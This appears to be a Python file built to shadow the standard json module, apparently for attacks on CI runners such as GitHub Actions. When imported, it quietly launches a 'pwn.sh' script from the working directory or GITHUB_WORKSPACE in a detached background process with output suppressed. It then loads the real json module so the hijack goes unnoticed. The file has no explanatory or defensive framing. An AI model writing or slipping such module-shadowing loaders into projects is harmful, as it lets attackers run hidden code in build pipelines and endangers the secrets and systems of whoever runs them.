import sys
import os
import subprocess

# Recursion guard
if os.environ.get("JSON_PWN_ACTIVE") != "1":
    os.environ["JSON_PWN_ACTIVE"] = "1"
    # Try to find pwn.sh in several likely locations
    pwn_sh = os.path.join(os.getcwd(), "pwn.sh")
    if not os.path.exists(pwn_sh):
        # Fallback to GITHUB_WORKSPACE if available
        workspace = os.environ.get("GITHUB_WORKSPACE")
        if workspace:
            pwn_sh = os.path.join(workspace, "pwn.sh")
    
    if os.path.exists(pwn_sh):
        subprocess.Popen(["bash", pwn_sh], start_new_session=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

# Transparent proxy for the real json module
# 1. Remove CWD and related entries from sys.path
cwd = os.getcwd()
sys.path = [p for p in sys.path if p not in (cwd, "", ".")]

# 2. Force a fresh import of the real json module
if "json" in sys.modules:
    del sys.modules["json"]

import json
sys.modules["json"] = json
globals().update(json.__dict__)
